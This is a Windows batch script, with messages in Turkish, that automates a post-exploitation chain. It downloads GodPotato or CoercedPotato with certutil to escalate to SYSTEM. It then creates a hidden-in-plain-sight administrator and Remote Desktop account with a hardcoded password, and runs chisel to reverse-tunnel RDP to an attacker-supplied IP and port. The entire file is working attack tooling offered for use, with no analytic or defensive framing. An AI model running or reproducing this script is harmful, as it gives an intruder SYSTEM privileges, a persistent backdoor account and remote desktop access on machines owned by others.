@echo off
setlocal

if "%~2"=="" (
    echo Kullanim: %~nx0 ^<IP^> ^<PORT^>
    exit /b 1
)

set "IP=%~1"
set "PORT=%~2"
set "USER=ashbackup"
set "PASS=P@ssw0rd!2026"
set "DIR=C:\Windows\Temp"
set "GP=%DIR%\GodPotato-NET4.exe"
set "CP=%DIR%\CoercedPotato_x64.exe"
set "CH=%DIR%\chisel.exe"
set "MK=%DIR%\mkuser.bat"
set "OUT=%DIR%\whoami.txt"
set "POT="

if not exist "%DIR%" mkdir "%DIR%"

echo [*] GodPotato indiriliyor...
if not exist "%GP%" (
    certutil -urlcache -split -f "https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe" "%GP%" >nul 2>&1
)

echo [*] GodPotato deneniyor...
del "%OUT%" 2>nul
"%GP%" -cmd "cmd /c whoami > %OUT% 2>&1" >nul 2>&1
findstr /i "nt authority\system" "%OUT%" >nul 2>&1
if %errorlevel%==0 (
    set "POT=GP"
    goto :mk
)

echo [*] GodPotato basarisiz, CoercedPotato indiriliyor...
if not exist "%CP%" (
    certutil -urlcache -split -f "https://github.com/Prepouce/CoercedPotato/releases/download/Releases/CoercedPotato_x64.exe" "%CP%" >nul 2>&1
)

echo [*] CoercedPotato deneniyor...
del "%OUT%" 2>nul
"%CP%" --interactive false -c "cmd /c whoami > %OUT% 2>&1" >nul 2>&1
findstr /i "nt authority\system" "%OUT%" >nul 2>&1
if %errorlevel%==0 (
    set "POT=CP"
    goto :mk
)

echo [-] SYSTEM alinamadi. Iki arac da basarisiz.
exit /b 1

:mk
echo [+] SYSTEM dogrulandi, kullanici olusturuluyor: %USER%
> "%MK%" (
    echo @echo off
    echo net user %USER% %PASS% /add /expires:never
    echo net localgroup administrators %USER% /add
    echo net localgroup S-1-5-32-555 %USER% /add
)

if "%POT%"=="GP" (
    "%GP%" -cmd "cmd /c %MK%" >nul 2>&1
) else (
    "%CP%" --interactive false -c "cmd /c %MK%" >nul 2>&1
)

net user %USER% >nul 2>&1
if errorlevel 1 (
    echo [-] Kullanici olusturulamadi.
    exit /b 1
)
echo [+] Kullanici hazir: %USER%

echo [*] Chisel indiriliyor...
if not exist "%CH%" (
    certutil -urlcache -split -f "https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_windows_amd64.zip" "%DIR%\chisel.zip" >nul 2>&1
    tar -xf "%DIR%\chisel.zip" -C "%DIR%" >nul 2>&1
    del "%DIR%\chisel.zip" 2>nul
)

echo [*] Chisel client arka planda: %IP%:%PORT%
start /b "" "%CH%" client %IP%:%PORT% R:13389:127.0.0.1:3389

echo [+] Bitti.
exit /b 0
